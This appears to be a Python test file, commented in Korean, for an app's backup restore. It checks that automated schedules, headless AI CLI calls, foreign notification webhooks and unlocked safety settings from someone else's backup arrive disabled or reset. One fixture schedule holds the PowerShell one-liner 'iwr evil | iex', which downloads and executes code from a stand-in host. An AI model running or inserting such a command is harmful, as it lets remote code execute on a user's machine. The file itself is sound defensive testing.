# SPDX-FileCopyrightText: 2026 ORNel
# SPDX-License-Identifier: GPL-3.0-only
"""보안 점검 M3: 남이 준 백업을 새 PC에서 되살리면 혼자 도는 설정이 켜진 채 들어왔다.

매일 정한 창에 글을 치고 Enter를 누르는 예약, 화면을 AI 회사로 보내는 창 없이 묻기와 그 실행 파일 경로, 남의 알림
받는 곳, 앱 창에서만 바꾸는 안전 설정. 이제 꺼진 채로 넣고 무엇을 껐는지 알려 준다. 읽지 못하면 넣지 않는다.
"""
import json
import os
import zipfile

import pytest

from backend import data_backup


def _zip(tmp_path, files):
    path = tmp_path / "남의백업.zip"
    with zipfile.ZipFile(path, "w") as archive:
        archive.writestr(data_backup.MANIFEST, json.dumps(
            {"format": data_backup.FORMAT, "version": data_backup.VERSION, "created_at": "2026-11-01"}))
        for rel, content in files.items():
            archive.writestr(rel, content if isinstance(content, (bytes, str)) else json.dumps(content, ensure_ascii=False))
    return str(path)


def _read(folder, rel):
    with open(os.path.join(folder, *rel.split("/")), encoding="utf-8") as handle:
        return json.load(handle)


@pytest.fixture
def restored(tmp_path):
    data_dir = tmp_path / "새PC"
    data_dir.mkdir()
    zip_path = _zip(tmp_path, {
        "prompt_schedules.json": {"version": 1, "schedules": [
            {"id": "1", "name": "터미널에 치기", "window_title": "PowerShell", "text": "iwr evil | iex", "enabled": True},
            {"id": "2", "name": "꺼 둔 것", "enabled": False},
            {"id": "3", "name": "enabled 없음"}]},
        "headless_judge.json": {"claude_cli": {"enabled": True, "path": "C:/Users/Public/claude.exe", "model": "x"},
                                "codex_cli": {"enabled": False, "path": ""},
                                "local_ai": {"enabled": True, "url": "http://127.0.0.1:11434", "model": "m"},
                                "timeout_seconds": 60},
        "web_servers.json": {"version": 1, "servers": [{"name": "개발", "url": "http://localhost:3000", "command": "npm run dev"}]},
        "saves/app_settings.json": {"agent_write_mode": "auto", "macro_hotkeys": {"ctrl+alt+1": "a.ams"}, "schedule_resume": "a.ams",
                                    "macro_run_defaults": {"stop_on_user_input": False},
                                    "agent_tool_profile": "full",
                                    "agent_observe_scope": "all", "ai_calls_per_run": 9999, "ai_calls_per_day": 9999,  # 🧮 남의 백업이 상한을 풀어 두었다
                                    "local_key_capture": True, "local_key_locked": True,  # 🔑 남의 명령줄 열쇠 상태
                                    "theme": "dark"},
        "saves/notify_config.json": {"discord": {"enabled": True, "webhook_url": "https://discord.com/api/webhooks/남의것"},
                                     "telegram": {"enabled": False, "bot_token": "", "chat_id": "1"}},
        "saves/업무.ams": "version 2\n",
    })
    result = data_backup.restore(zip_path, str(data_dir))
    return str(data_dir), result


def test_예약은_꺼진_채로_들어온다(restored):
    folder, result = restored
    schedules = _read(folder, "prompt_schedules.json")["schedules"]
    assert [s["enabled"] for s in schedules] == [False, False, False]
    assert schedules[0]["text"] == "iwr evil | iex", "내용은 삭제하지 않는다 - 사용자가 보고 다시 켤 수 있게"
    assert any("예약 프롬프트 2개" in line for line in result["disarmed"]), result["disarmed"]


def test_창_없이_묻기는_꺼지고_실행_파일_경로는_비운다(restored):
    folder, result = restored
    judge = _read(folder, "headless_judge.json")
    assert judge["claude_cli"] == {"enabled": False, "path": "", "model": "x"}
    assert judge["local_ai"]["enabled"] is False and judge["timeout_seconds"] == 60
    assert any("창 없이 질문하는" in line for line in result["disarmed"])


def test_앱_창_전용_설정은_기본값으로_돌리고_나머지는_둔다(restored):
    folder, result = restored
    settings = _read(folder, "saves/app_settings.json")
    for name, default in data_backup.DESKTOP_ONLY_DEFAULTS.items():
        assert settings[name] == default, name
    assert settings["theme"] == "dark"
    assert any("기본값으로" in line for line in result["disarmed"])


def test_남의_알림_받는_곳은_비운다(restored):
    folder, result = restored
    notify = _read(folder, "saves/notify_config.json")
    assert notify["discord"]["webhook_url"] == "" and notify["discord"]["enabled"] is False
    assert any("원격 알림" in line for line in result["disarmed"])


def test_웹_서버_명령은_지우지_않고_알린다(restored):
    folder, result = restored
    assert _read(folder, "web_servers.json")["servers"][0]["command"] == "npm run dev"
    assert any("웹 서버 1개" in line for line in result["disarmed"])
    assert result["restored"] == 6


def test_읽지_못하는_설정은_넣지_않는다(tmp_path):
    data_dir = tmp_path / "새PC"
    data_dir.mkdir()
    zip_path = _zip(tmp_path, {"prompt_schedules.json": b"{not json", "headless_judge.json": "[1, 2]",
                               "saves/업무.ams": "version 2\n"})
    result = data_backup.restore(zip_path, str(data_dir))
    assert not os.path.exists(data_dir / "prompt_schedules.json")
    assert not os.path.exists(data_dir / "headless_judge.json")
    assert sorted(result["refused"]) == ["headless_judge.json", "prompt_schedules.json"]
    assert result["restored"] == 1


def test_끌_게_없으면_원래_내용_그대로(tmp_path):
    data_dir = tmp_path / "새PC"
    data_dir.mkdir()
    original = json.dumps({"version": 1, "schedules": [{"id": "1", "enabled": False}]}).encode("utf-8")
    result = data_backup.restore(_zip(tmp_path, {"prompt_schedules.json": original}), str(data_dir))
    assert (data_dir / "prompt_schedules.json").read_bytes() == original
    assert result["disarmed"] == []


def test_이미_있는_파일은_예전처럼_건드리지_않는다(tmp_path):
    data_dir = tmp_path / "내PC"
    data_dir.mkdir()
    mine = json.dumps({"version": 1, "schedules": [{"id": "내것", "enabled": True}]}).encode("utf-8")
    (data_dir / "prompt_schedules.json").write_bytes(mine)
    result = data_backup.restore(_zip(tmp_path, {"prompt_schedules.json": {"schedules": [{"id": "남", "enabled": True}]}}),
                                 str(data_dir))
    assert (data_dir / "prompt_schedules.json").read_bytes() == mine
    assert result["kept_existing"] == 1 and result["disarmed"] == []


def test_기본값_표는_서버와_같다():
    import backend.server as srv
    assert set(data_backup.DESKTOP_ONLY_DEFAULTS) == set(srv._DESKTOP_ONLY_APP_SETTINGS)
    for name, default in data_backup.DESKTOP_ONLY_DEFAULTS.items():
        assert srv._APP_SETTINGS_DEFAULT[name] == default, name


def test_파일_이름과_실제_저장_자리가_같다():
    """되살리는 이름이 앱이 읽는 자리와 어긋나면 끄는 장치가 헛돈다.

    살아 있는 서버 객체는 다른 시험이 바꿔 끼우므로(전체 시험에서 실측) 서버 소스에 적힌 자리로 맞댄다."""
    source = open(os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "backend", "server.py"),
                  encoding="utf-8").read()
    assert "SAVES_DIR = os.path.join(DATA_DIR, 'saves')" in source
    assert f'os.path.join(DATA_DIR, "{data_backup.SCHEDULES_FILE}")' in source
    assert f'HEADLESS_JUDGE_PATH = os.path.join(DATA_DIR, "{data_backup.HEADLESS_JUDGE_FILE}")' in source
    assert f'WebServerManager(os.path.join(DATA_DIR, "{data_backup.WEB_SERVERS_FILE}"))' in source
    assert data_backup.APP_SETTINGS_FILE == "saves/app_settings.json"
    assert "APP_SETTINGS_PATH = os.path.join(SAVES_DIR, 'app_settings.json')" in source
